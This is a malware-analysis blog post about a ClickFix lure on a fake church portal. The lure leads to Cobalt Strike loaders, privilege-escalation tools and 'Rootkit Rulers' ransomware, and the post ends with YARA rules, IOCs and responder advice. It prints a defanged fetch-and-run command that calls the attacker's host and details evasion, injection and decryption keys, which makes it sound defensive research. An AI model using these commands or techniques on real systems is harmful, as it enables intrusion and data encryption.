---
title: A fake church portal, multiple Cobalt Strike beacons and “Rootkit Rulers” ransomware that mails its own key
source: https://sidequest-lab.com/2026/12/31/a-fake-church-portal-multiple-cobalt-strike-beacons-and-rootkit-rulers-ransomware-that-mails-its-own-key/
source_host: sidequest-lab.com
clip_date: 2026-12-31T23:32:01+08:00
trace_id: 031b597d-8a58-42fa-960a-0fbeaed985ba
content_hash: 19a64024ec46a38ce602b59d014c047a28aba605268af75920d45262bd1578fa
status: synced
tags: []
series: null
feed_source: Sidequest Lab·恶意软件逆向
ai_summary: null
ai_summary_style: null
images_status:
  total: 2
  succeeded: 2
  failed_urls: []
notion_page_id: 44775244-d011-8185-b510-c76b9468d182
ioc:
  cves: []
  cwes: []
  hashes:
    - 01086b75bae05800275dbd51efe0583b256da667a9b05e6baeefe87450fc138c
    - 089ff85990c533d1588df4baf33f9e1df40a1018a3f95fbfe6ce0ac831cc1064
    - 3c186640d316f4badb6f98e2b95d9244e34d7c4362b41c19e27ccab587f8f12f
    - 5768cffac723b53d5d846cc9e0c1a0acf973d668f2495045bdfe30eb3888e02f
    - 613391637efccf1d982dc051fd8de8ff910d7daa91dc23bb8beb2a9d59683bf7
    - 848b906568b3812eaa56bbe424b36ceecee184ad6d13a46344414ebd2d4a2603
    - 8b37a668ed7c136d32383d1b1dab61a2513ac9ecd11793278ada36037bdf82f3
    - 957f23294a56d37ed42acbfd38dc1dfbd48727eedcd48a0851f90ef17187289b
    - 9a2c4ceb40522b4e6e8b89f2eddcb369bf05771e6b8b46b8c97f19230f7c9be1
    - 9a3479c9846d5897d77f2e19af05b20857484959c5451f50d44f941a8b217228
    - a879dd189031cae43d3f51d9cdb77a74adf0c39ce1c99bf88c0170e5cbc5222b
    - ca346375435a8cdf8509d98a6b9bec70c41f8610d6bfbb841b5eebb40048a679
    - da60d62441d1b8c57c89b760620e9289b5e57079e3522f7cdd68a088feba1bfb
    - f7d3562f0bda05766fdbdfc7f60be1aba66e024d0aec8da4f1d788b15ed5fdf7
  domains:
    - gmail.com
    - hopefellowship-documentsportal.pages.dev
    - protonmail.com
  tools: []
  techniques: []
---

It starts with a checkbox. A page that looks like the document portal of a small church asks you to prove you are human, the way Cloudflare does a hundred times a day. Tick it, and the page asks for three keystrokes: Windows+R, Ctrl+V, Enter. Anyone who does that has just run a command the page quietly put in their clipboard. A few seconds later a Cobalt Strike beacon is running in their memory.

I found the toolkit behind that page in an open directory on 46.19.140\[.\]50. It wasn’t a polished release. It was a working folder, full of numbered variants, debug logs and half-finished experiments. That made it unusually instructive: it shows the lure, the custom loaders, eight Cobalt Strike beacons tied to one teamserver, two privilege-escalation tools and, at the end of the line, a home-made ransomware called **“Rootkit Rulers”**. The ransomware has one design decision I keep coming back to: it e-mails every victim’s decryption key to a hard-coded Gmail account. I’ll come back to what that means for victims, and to the second place where the key survives.

![Infection flow: a ClickFix fake bot check on a fake church portal makes the user run a curl command that fetches x.cmd; x.cmd downloads payload.dll and starts it with InstallUtil; the DLL fetches and ChaCha20-decrypts a Cobalt Strike beacon that runs in memory and calls back to 46.19.140\[.\]50:8443. Seven more beacons from other loaders call complianceportals\[.\]com, and the same server stages the "Rootkit Rulers" ransomware that mails its key via Gmail.](https://sidequest-lab.com/wp-content/uploads/2026/12/46.19.140.50_flow.jpg?w=1024)

Infection flow: a ClickFix fake bot check on a fake church portal makes the user run a curl command that fetches x.cmd; x.cmd downloads payload.dll and starts it with InstallUtil; the DLL fetches and ChaCha20-decrypts a Cobalt Strike beacon that runs in memory and calls back to 46.19.140\[.\]50:8443. Seven more beacons from other loaders call complianceportals\[.\]com, and the same server stages the "Rootkit Rulers" ransomware that mails its key via Gmail.

**The short version.** Delivery is ClickFix on an abused Cloudflare Pages site. A small.NET loader, started through the signed `InstallUtil.exe`, fetches a ChaCha20-encrypted Cobalt Strike beacon that calls home to 46.19.140\[.\]50:8443. Seven more beacons in the folder share the same teamserver key, which ties the IP to a second C2 domain, complianceportals\[.\]com. The ransomware encrypts every user profile with a random Fernet key, sends the key to `theggladiators[@]gmail[.]com`, and claims a data theft its code never performs. Everything was built between 10 and 26 November 2026. YARA rules, hunting leads and IOCs are at the end.

* * *

## A working folder, left open

The server sits in AS51852 (Private Layer, registered in Panama), a network that shows up in abuse reports more often than most. Its web server on port 8080 listed its contents to anyone who asked.

What I found reads like a developer’s desk. There are three versions of the same PowerShell loader (`elev.ps1`, `elev2.ps1`, `elev3.ps1`), three builds of an injector (`p3.dll` to `p5.dll`), three launchers that differ in small details. Nearly every tool writes a debug log, and a test folder called `C:\FinalProject2026\` is hard-coded in several of them. Someone was testing stage after stage on a lab machine and kept the results in a folder they forgot to close.

That project name might sound like a course assignment or a red-team exercise. Everything around it argues against that reading: a cracked Cobalt Strike build, hosting that tolerates abuse, a themed lure on a real third-party service, a C2 domain dressed up as compliance tooling, and a finished ransomware with an extortion note. I treat it as criminal tooling.

* * *

## “Verify you are human”

The lure lives at `hopefellowship-documentsportal[.]pages[.]dev`, a free Cloudflare Pages site. Behind a blur it shows the “Hope Fellowship – Document Ledger”, stamped “Registry Office – Confidential”: a covenant, a building fund statement, a membership register, trustee minutes, a safeguarding policy, all dated November 2026. These are the records a congregation keeps, and they are exactly the kind of thing a member or a volunteer would click on. On top sits a dark box with the church’s name and a “Verify you are human” checkbox, signed “Cloudflare – Performance & security”.

![The ClickFix lure: a blurred "Hope Fellowship - Document Ledger" behind a fake Cloudflare "Verify you are human" box](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/c5274f5374b3382f.png)

The ClickFix lure: a blurred "Hope Fellowship - Document Ledger" behind a fake Cloudflare "Verify you are human" box

Tick the box and it spins for a moment (“Checking your browser…”), then turns orange: *“To verify your request, follow the instructions below.”* Press Windows+R. Press Ctrl+V. Press Enter. A reference number and a “Running diagnostics” footer make it look like routine.

![The ClickFix instructions: Windows + R, Ctrl + V, Enter](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/63abf3b2e70aac00.png)

The ClickFix instructions: Windows + R, Ctrl + V, Enter

By the time the instructions appear, the page has already written this into the clipboard:

```
cmd /c "curl -sLf -o %TEMP%\x.cmd hxxps://hopefellowship-documentsportal[.]pages[.]dev/x.cmd & %TEMP%\x.cmd"
```

This technique is known as **ClickFix**, and its strength is that there is nothing to block. No attachment passes a mail filter, the browser never downloads an executable and no exploit is used. The victim opens the Run dialog and types the attacker’s command themselves, with their own rights. The weakness is equally plain: no real CAPTCHA has ever asked anyone to press keyboard shortcuts. For responders there is a gift as well. Commands typed into the Run dialog are kept in the user’s `RunMRU` registry key, so a ClickFix infection usually leaves its exact command line behind.

I don’t know how visitors reach the page: a mail, a messenger link, a search ad. The theme points at members or staff of a congregation. Whether a real church of that name is being impersonated, I did not determine.

* * *

## Three hundred kilobytes, decrypted twice

The pasted command downloads `x.cmd` into the temp folder and runs it. The open directory held a 219-byte `x.cmd` that fits exactly, and I assume the downloaded version and this version are the same or very close. It uses Windows’ built-in `curl.exe` to download `payload.dll` as `%TEMP%\w.dll` and hands it to `InstallUtil.exe /logfile= /LogToConsole=false`. InstallUtil is a signed part of the.NET Framework that runs the installer class of any assembly you give it. The DLL has one for exactly this purpose, so the malware starts as a child of a trusted Microsoft binary, and the empty log parameters make sure InstallUtil leaves no trace of its own.

`payload.dll` is only 9 KB and not obfuscated, so its logic was quick to follow. It downloads `hxxp://46.19.140[.]50:8080/p.bin` with nothing but `Mozilla/5.0` as its User-Agent and decrypts it with ChaCha20. The author made a small effort to hide the key: a class called `K` holds two 32-byte arrays, `OBF` and `MASK`, and the real key is their XOR. Combined with the 8-byte nonce in the same class, that was enough to decrypt `p.bin` offline. Before running anything, the loader hashes the plaintext with FNV-1a and compares the result with a stored value. My decryption produced exactly that value, which is a pleasant way to know that I got it right.

The rest is classic shellcode loading done with some care. The names of the three Windows functions it needs (`VirtualAlloc`, `VirtualProtect`, `CreateThread`) are assembled from integer arrays at runtime, so they never appear as strings. The memory is allocated as read-write, filled, then switched to read-execute before the thread starts: it avoids the read-write-execute pages that many security tools watch for. What runs is a 300 KB reflective DLL, a stageless x64 Cobalt Strike beacon that never touches the disk and calls home to 46.19.140\[.\]50 on port 8443.

* * *

## One implant, many wrappers

The rest of the folder shows the operator trying out other ways to deliver the same implant, and each wrapper came apart with its own key.

An older launcher chain starts with `run.cmd`. Before doing anything else it tells Microsoft Defender to look away: `Add-MpPreference` excludes `C:\ProgramData`, `C:\Windows\Temp`, the processes `wscript.exe` and `powershell.exe`, and the file extensions `.vbs` and `.b64`. The last one is rarely seen and makes a good hunting lead. It then starts a hidden VBScript, `h2.vbs`, which fetches `payload.b64` and `a2.ps1` from the same Cloudflare Pages site (its predecessor `h.vbs` used the open directory directly). `a2.ps1` decodes the base64 file and loads it with `Assembly.Load`, so the.NET loader runs from memory without ever being written to disk as a DLL. From there it is the same story: `payload.dll`, `p.bin`, beacon.

The three `elev*.ps1` scripts take a heavier approach. They download `beacon.enc` from port 9998 and peel three layers off it: AES-CBC, then a 32-byte XOR, then AES-CBC again. A fourth file, `tpl.ps1`, is the same script with placeholders like `__K1__`, which tells me the operator generates fresh keys for every build. Only the keys in `elev3.ps1` opened the `beacon.enc` I had, and the result was byte for byte the `beacon.bin` sitting next to it on the server.

`beacon.bin`, in turn, is Donut shellcode: a generic packer that turns.NET assemblies into position-independent code. Inside its encrypted instance I found a.NET assembly identical to `p5.dll`, the latest of three injector builds. The injectors carry their beacon as base64 XORed with a single byte, a different byte in each build. They hide any console or terminal window, start `cmd.exe /c ping -t 127.0.0.1` and inject the beacon into it with the textbook trio `VirtualAllocEx`, `WriteProcessMemory` and `CreateRemoteThread`. If that fails they try `svchost.exe -k netsvcs`, and as a last resort their own process. The endless ping is a smart choice of host: it never exits, and nobody looks at it.

Finally there is the stock output. Three PowerShell payloads use Cobalt Strike’s own template, with the beacon XORed with 35, and a file named `svchost.exe` is an unmodified Artifact Kit executable with its beacon XORed with a 4-byte key.

* * *

## Eight beacons, one teamserver

With eight beacons decrypted, the interesting question was whether they all belong together. Cobalt Strike stores its configuration XORed with `0x2E`, and once decoded each beacon carries the RSA public key of the teamserver it reports to. All eight carry the same one (SHA-256 of the DER key `ca346375435a8cdf8509d98a6b9bec70c41f8610d6bfbb841b5eebb40048a679`). That is the strongest link in this case: whoever holds the matching private key controls every one of these implants.

They also share the watermark `987654321`. That number is famous for the wrong reasons: it marks a cracked Cobalt Strike build that circulates widely, so it says “pirated copy”, not “this operator”. The beacons are configured identically in their habits: they check in every 60 seconds with no jitter, use `rundll32.exe` as the process to spawn for post-exploitation jobs, and have no kill date.

Where they differ is the front door. The `p.bin` beacon and one PowerShell payload talk HTTPS straight to 46.19.140\[.\]50:8443 and dress up as Amazon traffic, fetching `/s/ref=nb_sb_noss_1`, posting to `/gp/cart/view.html` and hiding their metadata in a cookie that starts with `sid=`. The six others connect to **complianceportals\[.\]com** on port 443, with requests to `/push`, `/ca` or `/dot.gif`, results posted to `/submit.php`, and old Internet Explorer User-Agents. The domain resolves to two known Cloudflare IP-addresses, so I cant say if they connect to the IP Adress identified but chances are high, that they do. The shared key shows it belongs to the same operator either way.

* * *

## Climbing to SYSTEM

Two small MinGW programs, both compiled on 12 November 2026, show where the operator wanted to go after the first foothold.

`uac_lua.exe` uses a well-known trick to skip the UAC prompt. Windows lets certain COM objects elevate themselves without asking, and one of them, CMSTPLUA, exposes a `ShellExec` method. The tool creates that object with the `Elevation:Administrator!new:` moniker and uses it to start `C:\FinalProject2026\sys_elevate.exe` with administrator rights. A PowerShell version of the same idea, `mon.ps1`, launches `C:\ProgramData\e7.cmd` instead. That file wasn’t in the open directory unfortunately.

`sys_elevate.exe` takes the last step. It enables SeDebugPrivilege, finds a `svchost.exe` running as SYSTEM, copies its access token and starts a new process with it. To make that process look less out of place, it sets `explorer.exe` as its fake parent. In the version I have, the new process is `notepad.exe`: a placeholder, the kind of thing you launch to prove a technique works before swapping in the real payload.

Around these tools sit two scripts that look for classic service misconfigurations (unquoted paths, SYSTEM services under writable folders), with a filter for laptop vendor services from Lenovo, Realtek, Intel, Synaptics and Elan. The public tools **Swarmer**, which plants persistence by writing an offline registry hive, and **sRDI** are staged too. I saw no sign that either was used.

* * *

## “Rootkit Rulers”

`rip.exe` is a 167 MB PyInstaller bundle, and almost all of that is accidental. The author packed their whole development environment into it, pandas, SciPy, matplotlib and OpenCV included, around three small modules of their own: `rip`, `uploader` and `countdown`. The bytecode targets Python 3.13.

The ransomware begins by checking for administrator rights and quits politely if it has none (“Not admin, quitting…”). That fits the escalation tools above, although nothing in the dump shows the hand-off. It then walks not the user’s home folder but its parent, which on Windows is `C:\Users\`, and so takes every profile on the machine. Executables, DLLs, drivers, installers, scripts and a few other types are skipped; everything else is a target.

For each run it creates a single random Fernet key, the Python standard for authenticated encryption (AES-128-CBC plus an HMAC-SHA256 signature). Then it writes a small report: a `uuid1` victim ID, the public IP as seen by `ifconfig.me`, the LAN IP, host name, user name and the key.

That report is the heart of the design, and its weak point. The `uploader` module encodes it in base64 and hides it in the least significant bits of a randomly coloured 300×300 PNG: textbook steganography. It then mails the image as `key.png` with the subject “Runasadmin – New Victim Key”, and, as if the author didn’t trust their own trick, puts the same report in clear text in the mail body as well. The mail goes out through Gmail’s SMTP servers, logged in as `theggladiators[@]gmail[.]com` with an app password that is simply written into the binary. The tool tries ports 465, 587 and 25 in turn. If every attempt fails, it **encrypts anyway**, and that victim’s key is gone for good.

Encryption is fast and plain. A thread pool in “aggressive” mode reads each file, encrypts it, writes the result to `<name>.tmp` and moves it over the original. Names and extensions stay as they were. There is no ransom note in each folder but instead a full-screen, always-on-top window takes over the screen and swallows the mouse: “ **#LOCKED. Your system was encrypted by Rootkit Rulers Ransomware** “, the victim’s details, a 72-hour countdown and the contact `rootkitrulers[@]protonmail[.]com`, with a QR code for the address dropped on the Desktop.

Two details tell more about the author than the rest. A function called `wipe_device()` would delete everything from the root of the drive, but the line that calls it is commented out. And the note’s threat that “employee records, financials, databases” shows that the operator is after stealing company’s sensitive data.

* * *

## The key that stays behind

Fernet with a random key is not something you break, and there is no key in the binary to recover. On paper the only copy of each victim’s key is in the operator’s Gmail inbox. That is a strange single point of failure for a criminal, and potentially good news for victims: a mailbox at a large provider can be preserved and requested by law enforcement.

Reading the bytecode closely turned up a second copy. After encryption the script overwrites its `key` variable with random bytes, which looks like careful key hygiene. But the report it built earlier, a string that contains the key as `'key': "b'…'"`, is never deleted, and the process that holds it doesn’t exit. It sits there drawing the countdown window for 72 hours, or sleeps for 72 hours if the window cannot be drawn. For three days, the key is readable in plain text in the memory of the running `rip.exe`.

So for anyone responding to a “Rootkit Rulers” infection, the order of operations matters. Don’t reboot, don’t log off, don’t kill the process or close the lock screen. Take a memory dump first, of the whole machine or at least of both `rip.exe` processes (PyInstaller runs a small launcher and the real Python child, the one with `python313.dll` loaded). The key is a 44-character base64 string ending in `=`, and in the report it sits right next to the victim ID and host name, which makes it easy to confirm. Fernet also makes it easy to prove: every encrypted file ends in an HMAC, and a candidate key that reproduces it is the right key, without any guessing.

Once the process is gone, the odds drop sharply. The only hope is that memory pages were written to disk: the page file, a (decompressed) hibernation file, a crash dump, or the memory files of a virtual machine. A network capture won’t help, because the mail always goes out over TLS. And if outbound SMTP was blocked, the key never left the machine at all, and memory is the only place it ever existed.

I wrote two small scripts for exactly this situation: one scans a memory image, page file or process dump for key candidates and checks each one against a few encrypted files, the other decrypts the files once the key is known and also peels off a second layer if the ransomware ran twice.

**If you are a responder working on a case with this ransomware contact me and I happily send you the scripts. (I know my mail address is nowhere public – on purpose – but you know my alias and my webpage domain so try that)**

* * *

## Who is behind it

The contents of the open directory point towards a single operator that built and staged everything on this server. The shared teamserver key, the uniform debug-logging style and the tight build window between 10 and 26 November 2026 point that way too. The operator is capable but not careful. They chain well-known techniques competently: ClickFix, signed-binary proxy execution, reflective.NET loading, CMSTPLUA elevation, token theft with a spoofed parent. At the same time they leave debug logs everywhere, publish their keys and folder structure in an open directory, and ship a ransomware whose only key escrow is a Gmail account reachable with credentials embedded in the binary.

The intended sequence is easy to picture: a visitor falls for the church portal, a Cobalt Strike session gives the operator a foothold, the escalation tools reach SYSTEM, and “Rootkit Rulers” encrypts the user profiles while the note bluffs about stolen data. I did not observe it as one run, though. The dump contains no victim data and no C2 logs, so I can’t say whether the kit has been used against real targets. Nor can I link the operator to a known group: the tooling is in English only, and the cracked watermark is shared by many unrelated actors.

* * *

## What defenders can do

The most effective defence against ClickFix is a sentence users can remember: **no CAPTCHA ever asks you to press Windows+R or paste anything.** Where staff don’t need the Run dialog, Group Policy can switch it off. On the detection side, the pasted command is the best signal this kit gives. Look for `cmd.exe` started from the Run dialog (an `explorer.exe` parent, a fresh `RunMRU` entry) with `curl` and `%TEMP%\x.cmd` in its command line, and for `InstallUtil.exe /logfile= /LogToConsole=false` on a DLL in a temp folder.

Further down the chain, a new Defender exclusion for `.b64` files, especially together with `wscript.exe` and `powershell.exe`, is worth an alert on its own. So is the process chain `wscript.exe` → `cmd.exe` → `curl.exe -sLf -o %TEMP%\…` → `powershell -ExecutionPolicy Bypass`. A hidden `cmd.exe /c ping -t 127.0.0.1` that receives a remote thread and then speaks HTTPS is the injector’s fingerprint. `dllhost.exe` hosting the CMSTPLUA object `{3E5FC7F9-9A51-4367-9063-A120244FBEC7}` and spawning `cmd.exe` is the UAC bypass and a SYSTEM process whose parent is `explorer.exe` is the token theft. The operator’s debug logs give the tools away even when they succeed: `C:\ProgramData\ex.log`, `C:\ProgramData\c.log`, `%TEMP%\p.log`, `%TEMP%\l2.log`, and anything under `C:\FinalProject2026\`.

For the ransomware, the network is the cheapest control. Workstations rarely have a reason to authenticate to `smtp.gmail.com`; blocking or alerting on SMTP logins to consumer mail services takes away the key delivery, and a mail with the subject “Runasadmin – New Victim Key” and an attachment `key.png` is unambiguous. On the host, watch for mass rewrites through `*.tmp` files under `C:\Users\` and a `qrcode.png` appearing on Desktops. Offline backups of user profiles remain the real safety net, because this ransomware changes no file names that would warn you.

If you are a victim, two things matter more than anything else: capture memory before touching the machine, and ask law enforcement to ask Google to preserve the key mailbox.

* * *

## YARA rules

Tested with yara-x on the open dir: Every targeted file matched and nothing else did, with no hits on a clean.NET/Mono library set. The ransomware rule targets the unpacked Python modules or process memory, because PyInstaller compresses them inside the EXE.

```bash
rule CS_Loader_DotNet_Injector
{
    meta:
        description = ".NET injector (InternalName payload.dll) with XOR'd base64 Cobalt Strike beacon; spawns cmd ping / svchost -k netsvcs and injects"
        author = "R4ruk"
        date = "2026-12-31"
        malware = "Cobalt Strike"
        hash1 = "3c186640d316f4badb6f98e2b95d9244e34d7c4362b41c19e27ccab587f8f12f"
        hash2 = "da60d62441d1b8c57c89b760620e9289b5e57079e3522f7cdd68a088feba1bfb"
    strings:
        $log_path = "C:\\ProgramData\\c.log" wide
        $inj_ping_host = "/c ping -t 127.0.0.1" wide
        $inj_svchost_netsvcs = "-k netsvcs" wide
        $inj_hide_terminal = "WindowsTerminalPreview" wide
        $inj_dbg_self_alloc = "self alloc" wide
        $inj_dbg_crt_fail = "crt fail" wide
    condition:
        uint16(0) == 0x5A4D and $log_path and 4 of ($inj_*)
}

rule CS_Loader_InstallUtil_ChaCha
{
    meta:
        description = ".NET InstallUtil/reflective loader that fetches p.bin, ChaCha20-decrypts it and checks FNV-1a before running a Cobalt Strike beacon"
        author = "R4ruk"
        date = "2026-12-31"
        malware = "Cobalt Strike"
        hash1 = "848b906568b3812eaa56bbe424b36ceecee184ad6d13a46344414ebd2d4a2603"
    strings:
        $log_fetch_failed = "fetch failed: " wide
        $log_fnv_check = " fnv " wide
        $log_fnv_want = " want " wide
        $log_file = "p.log" wide
        $installer_attr = "RunInstaller" ascii
        $chacha_class = "ChaCha" ascii
        $fnv_class = "Fnv" ascii
    condition:
        uint16(0) == 0x5A4D and 5 of them
}

rule Tool_CMSTPLUA_UAC_and_TokenSteal
{
    meta:
        description = "MinGW tools: CMSTPLUA UAC bypass launcher and SYSTEM svchost token theft with parent-PID spoofing"
        author = "R4ruk"
        date = "2026-12-31"
        tool = "sys_elevate / uac_lua"
        hash1 = "613391637efccf1d982dc051fd8de8ff910d7daa91dc23bb8beb2a9d59683bf7"
        hash2 = "957f23294a56d37ed42acbfd38dc1dfbd48727eedcd48a0851f90ef17187289b"
    strings:
        $project_path = "FinalProject2026" ascii wide
        $cmstplua_moniker = "Elevation:Administrator!new:{3E5FC7F9-9A51-4367-9063-A120244FBEC7}" ascii wide
        $tok_sedebug_missing = "[!] SeDebug NOT held -> Path B" ascii
        $tok_no_system_svchost = "[!] no openable SYSTEM svchost" ascii
        $tok_parent_spoof = "(parent=explorer)" ascii
    condition:
        uint16(0) == 0x5A4D and ($project_path and $cmstplua_moniker or 2 of ($tok_*))
}

rule CS_PS1_Stager_ThreeLayer
{
    meta:
        description = "PowerShell shellcode loader: AES-CBC -> 32-byte XOR -> AES-CBC from :9998/beacon.enc"
        author = "R4ruk"
        date = "2026-12-31"
        malware = "Cobalt Strike"
        hash1 = "a879dd189031cae43d3f51d9cdb77a74adf0c39ce1c99bf88c0170e5cbc5222b"
    strings:
        $payload_name = "beacon.enc" ascii
        $project_path = "FinalProject2026" ascii
        $aes_nopad_dotnet = "PaddingMode.None" ascii
        $aes_nopad_ps = "Padding='None'" ascii
        $xor32_index = "% 32]" ascii
    condition:
        filesize < 20KB and $payload_name and ($project_path or $xor32_index) and ($aes_nopad_dotnet or $aes_nopad_ps)
}

rule Ransom_RootkitRulers_PyBytecode
{
    meta:
        description = "Rootkit Rulers ransomware (PyInstaller): operator modules rip/uploader/countdown as extracted bytecode or in memory"
        author = "R4ruk"
        date = "2026-12-31"
        malware = "Rootkit Rulers"
        hash1 = "01086b75bae05800275dbd51efe0583b256da667a9b05e6baeefe87450fc138c"
    strings:
        $mail_key_drop = "theggladiators@gmail.com" ascii wide
        $mail_ransom_contact = "rootkitrulers@protonmail.com" ascii wide
        $str_brand = "Rootkit Rulers Ransomware" ascii wide
        $str_mail_subject = "Runasadmin - New Victim Key" ascii wide
        $str_report_title = "Runasadmin Key Report" ascii wide
        $str_wipe_skipped = "[*] Wipe step skipped (commented out)." ascii
        $str_not_admin = "Not admin, quitting..." ascii
        $str_key_attachment = "attachment; filename=\"key.png\"" ascii
        $str_skip_extensions = "unimportant_extensions" ascii
    condition:
        any of ($mail_*) or 2 of ($str_*)
}
```

* * *

## IOCs

| Type | Indicator | Context |
| --- | --- | --- |
| IPv4 | 46.19.140\[.\]50 | Open directory (:8080), payloads (:9998), Cobalt Strike HTTPS (:8443) |
| Domain | complianceportals\[.\]com | Cobalt Strike HTTPS C2 |
| Domain | hopefellowship-documentsportal\[.\]pages\[.\]dev | ClickFix lure page and payload mirror (Cloudflare Pages) |
| URL | hxxps://hopefellowship-documentsportal\[.\]pages\[.\]dev/x.cmd | Fetched by the pasted ClickFix command |
| URL | hxxp://46.19.140\[.\]50:8080/p.bin | ChaCha20-encrypted beacon |
| URL | hxxp://46.19.140\[.\]50:9998/beacon.enc | AES/XOR/AES-wrapped beacon |
| URL | hxxps://46.19.140\[.\]50:8443/s/ref=nb_sb_noss_1 | Beacon GET (profile A) |
| E-mail | theggladiators\[@\]gmail\[.\]com | Ransomware key drop |
| E-mail | rootkitrulers\[@\]protonmail\[.\]com | Ransom contact |
| Beacon key | SHA-256 `ca346375435a8cdf8509d98a6b9bec70c41f8610d6bfbb841b5eebb40048a679` | Teamserver RSA public key (DER) |
| SHA-256 | `01086b75bae05800275dbd51efe0583b256da667a9b05e6baeefe87450fc138c` | rip.exe, “Rootkit Rulers” ransomware |
| SHA-256 | `848b906568b3812eaa56bbe424b36ceecee184ad6d13a46344414ebd2d4a2603` | payload.dll, ChaCha20 loader |
| SHA-256 | `f7d3562f0bda05766fdbdfc7f60be1aba66e024d0aec8da4f1d788b15ed5fdf7` | p.bin, encrypted beacon |
| SHA-256 | `9a3479c9846d5897d77f2e19af05b20857484959c5451f50d44f941a8b217228` | beacon.bin, Donut shellcode |
| SHA-256 | `3c186640d316f4badb6f98e2b95d9244e34d7c4362b41c19e27ccab587f8f12f` | p5.dll,.NET injector |
| SHA-256 | `8b37a668ed7c136d32383d1b1dab61a2513ac9ecd11793278ada36037bdf82f3` | svchost.exe, Artifact Kit beacon |
| SHA-256 | `613391637efccf1d982dc051fd8de8ff910d7daa91dc23bb8beb2a9d59683bf7` | sys_elevate.exe |
| SHA-256 | `957f23294a56d37ed42acbfd38dc1dfbd48727eedcd48a0851f90ef17187289b` | uac_lua.exe |
| SHA-256 | `089ff85990c533d1588df4baf33f9e1df40a1018a3f95fbfe6ce0ac831cc1064` | h2.vbs |
| SHA-256 | `9a2c4ceb40522b4e6e8b89f2eddcb369bf05771e6b8b46b8c97f19230f7c9be1` | x.cmd (copy on:8080) |

* * *

### Notes for researchers

`p.bin` uses the original 64-bit-nonce ChaCha20 with 20 rounds. The key, `K.OBF XOR K.MASK`, is `5768cffac723b53d5d846cc9e0c1a0acf973d668f2495045bdfe30eb3888e02f`, the nonce `af93b02ea22dc198`, and the FNV-1a check value `0x15AB2840`. `beacon.enc` opens with the `elev3.ps1` keys (AES-CBC K3/IV3, 32-byte XOR, AES-CBC K1/IV1, then 4 padding bytes stripped) and gives `beacon.bin`. The injectors’ single-byte XOR keys are 0x71 (`p3.dll`), 0x76 (`p4.dll`) and 0xCD (`p5.dll`); the Artifact Kit key is `983f5ab7`, the PowerShell template XOR 35, the beacon config XOR 0x2E. PE build timestamps (UTC): injectors 2026-11-10, privilege tools 2026-11-12, `payload.dll` 2026-11-26. The `rip.exe` timestamp of 2026-09-26 belongs to the PyInstaller bootloader, not to the operator’s build.

Wish you all a happy and safe new year!

R4ruk
